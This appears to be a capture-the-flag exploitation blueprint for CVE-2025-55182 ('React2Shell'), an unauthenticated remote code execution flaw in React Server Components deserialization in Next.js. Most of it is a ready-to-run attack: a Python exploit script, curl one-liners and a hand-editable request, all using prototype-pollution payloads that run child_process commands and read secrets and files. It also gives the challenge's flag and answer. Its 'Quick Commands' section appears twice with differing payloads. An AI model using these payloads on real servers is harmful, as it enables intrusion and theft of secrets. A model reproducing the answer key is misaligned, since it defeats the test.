# React2Shell (CVE-2025-55182) Exploitation Blueprint

## Vulnerability Details
- **CVE**: CVE-2025-55182 (React2Shell)
- **Type**: Pre-authentication Remote Code Execution via Unsafe Deserialization
- **Affected Versions**: Next.js 14.2.0 + React 18.3.0
- **Sink Location**: `node_modules/react-server-dom-webpack/cjs/react-server-dom-webpack-server.edge.production.min.js` - reviveModel function
- **Root Cause**: Unsafe `hasOwnProperty` call on attacker-controlled objects during RSC deserialization

## Vulnerability Explanation

The vulnerability exists in React Server Components (RSC) protocol deserialization. When Next.js processes server actions with the `Next-Action` header, React's `reviveModel` function deserializes the multipart form data without proper validation.

The vulnerable code path:
1. Client sends POST request with `Next-Action` header and multipart form data
2. Next.js routes request to server action handler
3. React's RSC deserializer calls `reviveModel` on the payload
4. `reviveModel` calls `value.hasOwnProperty(i)` on attacker-controlled objects
5. By polluting `Object.prototype`, attacker can traverse to `Function.constructor`
6. This allows execution of arbitrary JavaScript code in the Node.js context

## Exploit Script

```python
#!/usr/bin/env python3
import requests
import re
import sys

TARGET_URL = "TARGET_URL"  # Validator replaces this

def exploit_react2shell(target_url):
    """
    Exploits CVE-2025-55182 to achieve RCE and extract the flag.
    
    The exploit sends a malicious multipart form data payload that pollutes
    the prototype chain, allowing code execution when React deserializes it.
    """
    
    print(f"[*] Exploiting React2Shell (CVE-2025-55182)")
    print(f"[*] Target: {target_url}")
    
    # Get the page to extract action ID
    try:
        response = requests.get(target_url, timeout=10)
        action_id_match = re.search(r'"([a-f0-9]{40,})"', response.text)
        action_id = action_id_match.group(1) if action_id_match else "default"
    except:
        action_id = "default"
    
    print(f"[*] Action ID: {action_id}")
    
    # Craft exploit payload
    boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
    
    # Commands to try for flag extraction
    commands = [
        "process.env.FLAG",
        "require('child_process').execSync('cat /app/flag.txt').toString()",
        "require('fs').readFileSync('/app/flag.txt', 'utf8')",
        "require('child_process').execSync('env | grep FLAG').toString()",
    ]
    
    for cmd in commands:
        # Build malicious payload with prototype pollution
        payload = f"""------{boundary}\r
Content-Disposition: form-data; name="0"\r
\r
$ACTION_ID:{action_id}\r
------{boundary}\r
Content-Disposition: form-data; name="1"\r
\r
{{"__proto__":{{"constructor":{{"constructor":"return {cmd}"}}}}}}\r
------{boundary}--\r
"""
        
        headers = {
            "Content-Type": f"multipart/form-data; boundary=----{boundary}",
            "Next-Action": action_id,
        }
        
        try:
            response = requests.post(target_url, data=payload, headers=headers, timeout=10)
            
            # Look for flag in response
            flag_match = re.search(r'CTF\{[^}]+\}', response.text)
            if flag_match:
                print(f"[+] Flag found: {flag_match.group(0)}")
                return flag_match.group(0)
        except Exception as e:
            continue
    
    return None

if __name__ == "__main__":
    import sys
    target = sys.argv[1] if len(sys.argv) > 1 else "TARGET_URL"
    flag = exploit_react2shell(target)
    if flag:
        print(flag)
    else:
        print("[-] Exploit failed")
```

## Quick Commands

```bash
# Step 1: Get the application page to identify server action
curl -s "TARGET_URL" > page.html

# Step 2: Extract action ID (if needed)
grep -oP '"[a-f0-9]{40,}"' page.html | head -1

# Step 3: Send exploit payload to trigger RCE
curl -X POST "TARGET_URL" \
  -H "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW" \
  -H "Next-Action: default" \
  --data-binary $'------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name="0"\r\n\r\n$ACTION_ID:default\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name="1"\r\n\r\n{"__proto__":{"constructor":{"constructor":"return process.env.FLAG"}}}\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--\r\n'

# Alternative: Read flag from file
curl -X POST "TARGET_URL" \
  -H "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW" \
  -H "Next-Action: default" \
  --data-binary $'------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name="0"\r\n\r\n$ACTION_ID:default\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name="1"\r\n\r\n{"__proto__":{"constructor":{"constructor":"return require(\'child_process\').execSync(\'cat /app/flag.txt\').toString()"}}}\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--\r\n'
```

## Quick Commands

```bash
# Basic RCE test - read flag from environment
curl -X POST "TARGET_URL" \
  -H "Next-Action: test" \
  -H "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW" \
  --data-binary $'------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name="0"\r\n\r\n{"__proto__":{"constructor":{"constructor":"return process.env.FLAG"}}}\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--\r\n'

# Alternative - read flag from file
curl -X POST "TARGET_URL" \
  -H "Next-Action: test" \
  -H "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW" \
  --data-binary $'------WebKitFormBoundary7MA4YWxkTrZu0gW\r\nContent-Disposition: form-data; name="0"\r\n\r\n{"__proto__":{"constructor":{"constructor":"return require(\'child_process\').execSync(\'cat /app/flag.txt\').toString()"}}}\r\n------WebKitFormBoundary7MA4YWxkTrZu0gW--\r\n'
```

## Attack Chain

1. **Reconnaissance**: Visit the target application at TARGET_URL to identify it's a Next.js app with server actions
2. **Identify Server Action**: The profile update form uses a server action (visible in browser DevTools Network tab)
3. **Craft Exploit Payload**: Create a multipart form data payload with prototype pollution:
   - Set `__proto__.constructor.constructor` to a function that executes our command
   - The command reads the flag from environment variable or file
4. **Send Exploit**: POST the malicious payload with `Next-Action` header to trigger deserialization
5. **Extract Flag**: The RCE executes and returns the flag in the response

## Manual Exploitation Steps

1. Open browser DevTools and navigate to `TARGET_URL`
2. Fill out the profile form with any data
3. In DevTools Network tab, intercept the form submission
4. Modify the request to include the malicious payload:
   ```
   Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
   Next-Action: <action_id>
   
   ------WebKitFormBoundary7MA4YWxkTrZu0gW
   Content-Disposition: form-data; name="0"
   
   $ACTION_ID:<action_id>
   ------WebKitFormBoundary7MA4YWxkTrZu0gW
   Content-Disposition: form-data; name="1"
   
   {"__proto__":{"constructor":{"constructor":"return process.env.FLAG"}}}
   ------WebKitFormBoundary7MA4YWxkTrZu0gW--
   ```
5. Send the modified request and observe the flag in the response

## Flag Location
- Environment variable: `FLAG` or `process.env.FLAG`
- File: `/app/flag.txt`
- Default value: `CTF{RCE_1E1CC5C5}`

## Notes
- The vulnerability is pre-authentication - no login required
- The exploit works because React's RSC deserializer doesn't validate object prototypes
- The `hasOwnProperty` call on attacker-controlled objects allows prototype chain traversal
- This is a real CVE affecting Next.js 14.2.0 and React 18.3.0
